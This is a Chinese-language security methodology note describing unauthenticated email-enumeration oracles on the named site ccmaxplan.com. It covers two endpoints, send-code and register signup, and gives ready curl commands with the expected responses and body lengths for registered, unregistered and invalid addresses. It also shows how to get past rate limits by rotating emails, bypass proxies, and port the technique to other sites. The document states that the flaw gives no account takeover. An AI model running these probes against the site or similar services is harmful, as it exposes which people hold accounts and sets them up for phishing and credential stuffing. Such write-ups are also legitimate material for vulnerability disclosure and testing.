# ccmaxplan 账号 API 零鉴权邮箱注册态枚举（双入口）

> 同一产品两条独立入口，判据与作用域不同，**不要混用、不要互相证明**：
> - 入口一 `POST /api/account/send-code`：已注册 200 + remainingSeconds vs 未注册 400 专属文案；可判 GoTrue 共享用户池（含主站）。
> - 入口二 `POST /api/account/register` `action=signup`：400/43B「已被注册」vs 400/50B「未验证」；只判本注册链，另有 400/39B 域名门禁当干扰态。

## 入口一：POST /api/account/send-code（三态文案 oracle）

### 一句话
无需任何凭据即可对任意邮箱判定「是否本站注册用户」：已注册 → `200 {"success":true,"remainingSeconds":60}` 并真实发码；格式合法但未注册 → `400 {"success":false,"message":"请确认邮箱已注册，或先创建账户"}`；格式非法 → `400` 另一条文案。限流只按邮箱原文 60 秒，**无 IP 级总额限制**，换邮箱即绕过，可无限枚举。

### 前置条件
- 零凭据（无 Cookie / 无 Authorization / 无 apikey）。
- 一个自控可收信邮箱做阳性对照（实测 mail.tm 的 fldubai.com 域可用）。
- `curl --noproxy '*'` 直连（server: railway-hikari）；走代理会得到挑战页/改写，是头号假阴性来源。

### 三态判据（必须三态齐做，否则会把「所有 400 都一样」误判成 oracle）

```bash
T=https://ccmaxplan.com
J='Content-Type: application/json'

# ① 阳性基线：已注册邮箱 → 200 + remainingSeconds
curl -sS --noproxy '*' -X POST "$T/api/account/send-code" -H "$J" \
  -d '{"email":"<self-owned-registered@example.com>"}' -w '\nHTTP=%{http_code}\n'
#   → HTTP 200 {"success":true,"remainingSeconds":60}
#   （实测 1 秒内收到 from support@payforchat.com 的 6 位验证码）

# ② oracle 另一态：格式合法但未注册 → 400 + 专属文案
curl -sS --noproxy '*' -X POST "$T/api/account/send-code" -H "$J" \
  -d '{"email":"zz-no-such-user-73289@fldubai.com"}' -w '\nHTTP=%{http_code}\n'
#   → HTTP 400 {"success":false,"message":"请确认邮箱已注册，或先创建账户"}
# 换第二个域复测，文案应逐字节相同（确认可对任意邮箱复用）

# ③ 第三态：格式非法 → 400 但文案不同（排除「所有 400 同一条拦截」）
curl -sS --noproxy '*' -X POST "$T/api/account/send-code" -H "$J" \
  -d '{"email":"not-an-email"}' -w '\nHTTP=%{http_code}\n'
#   → HTTP 400 {"success":false,"message":"请输入有效的邮箱地址"}
# 空串 "" / 空对象 {} 同落此分支
```

### 限流形态（判「按邮箱不按 IP」）

```bash
# 同一邮箱原文重发 → 429
#   {"success":false,"message":"请 44 秒后重试","remainingSeconds":44}   （窗口 60s）
# 立刻换一个新邮箱 → 200 {"success":true,"remainingSeconds":60}
```
⇒ 无 IP 级全局熔断，每个不同邮箱独立发码，枚举可无限推进。

## 入口二：POST /api/account/register `action=signup`（体长二态 oracle，作用域更窄）

与入口一是**两条不同入口**：send-code 的 `action=send` 对已注册/未注册一律 `200`/63B（同文案），**没有**分叉，不可互相替代。

### 前置条件
- 零凭据（无 Cookie / 无 Authorization / 无 apikey），`curl --noproxy '*'` 直连。
- 目标邮箱必须落在站点允许的注册域白名单内（实测公共域如 gmail.com / outlook.com 可用）；**非白名单域一律被域名门禁拦成 39B**，无法枚举。
- 串行 ≥2.4s（实测 8 发未触发 429 或人机校验，但仍应限速）。

### 三态判据（43B vs 50B 才是 oracle，39B 是门禁，必做对照）

```bash
T=https://ccmaxplan.com; J='Content-Type: application/json'

# ① 阳性：本注册链已建号 → 400 / 43B
curl -sS --noproxy '*' -X POST "$T/api/account/register" -H "$J" \
  -d '{"action":"signup","email":"<已在本链注册的邮箱>","password":"Probe!23AaZz"}' \
  -w '\nHTTP=%{http_code} %{size_download}B\n'
#   → HTTP 400  43B  {"success":false,"message":"该邮箱已被注册，请直接登录"}

# ② 阴性：同白名单域、从未注册 → 400 / 50B（多取样，应逐字节一致）
curl -sS --noproxy '*' -X POST "$T/api/account/register" -H "$J" \
  -d '{"action":"signup","email":"zz-<rand>@gmail.com","password":"Probe!23AaZz"}' \
  -w '\nHTTP=%{http_code} %{size_download}B\n'
#   → HTTP 400  50B  {"success":false,"message":"邮箱未验证或验证已过期，请重新获取验证码"}
#   实测 4 个样本一致：2 个自控域内新址 + gmail.com 随机址 + outlook.com 随机址

# ③ 门禁校准（必做，防误读成 oracle）：白名单外域，无论邮箱是否存在 → 400 / 39B
curl -sS --noproxy '*' -X POST "$T/api/account/register" -H "$J" \
  -d '{"action":"signup","email":"zz-<rand>@example.org","password":"Probe!23AaZz"}' \
  -w '\nHTTP=%{http_code} %{size_download}B\n'
#   → HTTP 400  39B  {"success":false,"message":"该邮箱不可用于注册"}
```

### 作用域（别超卖）
- 只泄露「该邮箱是否在 ccmaxplan 这条注册链完成建号」；**不覆盖**主站/GoTrue 全池 —— 对照样本中主站侧已完成注册的邮箱（另一条用户池 uid）落进 50B「邮箱未验证」态，说明入口二判不了它。
- 受域名白名单限制，不能对任意域枚举。
- 不泄露任何账号属性；**不含接管**：`action=verify` 的 `code` 与 `email` 严格绑定且一次性（A 的真码配 B 邮箱、配主站管理员邮箱均为 400「验证码已过期或不存在」，重放旧码同样 400），且 verify 成功响应只有 `{"success":true,"verified":true}`，不含 session/access_token。
- 证伪条件：若已注册与未注册返回同一状态码且同一文案/体长，或 verify 能跨邮箱换出会话，则本入口结论不成立。

## 影响边界（两个入口共同，必须如实写，别超卖）
- 入口一产出**不包含验证码**：响应体只含 `success/remainingSeconds`；`GET /api/account/send-code` = 405，`/api/account/verify|session` = 404。
- **换不到会话**：底层 Supabase GoTrue `POST /auth/v1/verify {type:email}` 严格按 `(email, token)` 绑定。实测 A 邮箱真码 → A 邮箱 200 出 session；A 真码 → B 邮箱 403 `{"error_code":"otp_expired"}`；B 邮箱 + `000000` → 403。
- ⇒ 仅限「注册态枚举」，不含账号接管、不含口令凭据强度验证放大。
- 未验证：是否可用于凭据复用验证前置筛选之外的场景（如结合密码找回链）。

## 失败时的常见原因
| 现象 | 原因 |
|---|---|
| 403 / HTML 挑战页 | 走了代理或被边缘层拦；`--noproxy '*'` 直连，必要时换出口 |
| 未注册邮箱也回 200（入口一） | 该部署已统一文案（oracle 不成立），或邮箱其实存在 |
| 所有输入都回同一条 400（入口一） | 命中的是格式门或统一失败页，不是三态；先跑第三态校准 |
| 连续 429（入口一） | 固定邮箱 60s 窗口；换邮箱继续，或退避后重试 |
| 入口二所有邮箱都 39B | 邮箱域不在白名单，命中的是域名门禁，**不是** oracle |
| 入口二已注册邮箱也回 50B | 该邮箱只建在主站/GoTrue 池、未在本注册链完成建号，或验证态已过期 |
| 入口二 43B/50B 不稳定 | 采样期间邮箱状态变化（刚注册/刚完成验证）；先固定一批对照再枚举 |
| 收不到信但返回 200 | 邮箱域被目标发信侧限流/进垃圾箱；阳性对照换域 |

## 移植性
同形态适用：任何「登录/注册发码或 signup 接口对不同注册态返回不同文案/体长」的自研站。通用方法固定为三步：先做**阳性对照**（自控已注册账号），再做**阴性对照**（同允许域、确定不存在），最后做**第三态校准**（格式非法 / 域名门禁 / 统一失败页），三者必须互不相同才成立；再补一发「换邮箱立刻成功」证明无 IP 级熔断。只做「已注册 vs 不存在」两发就下结论，是本类 oracle 最常见的假阳性来源。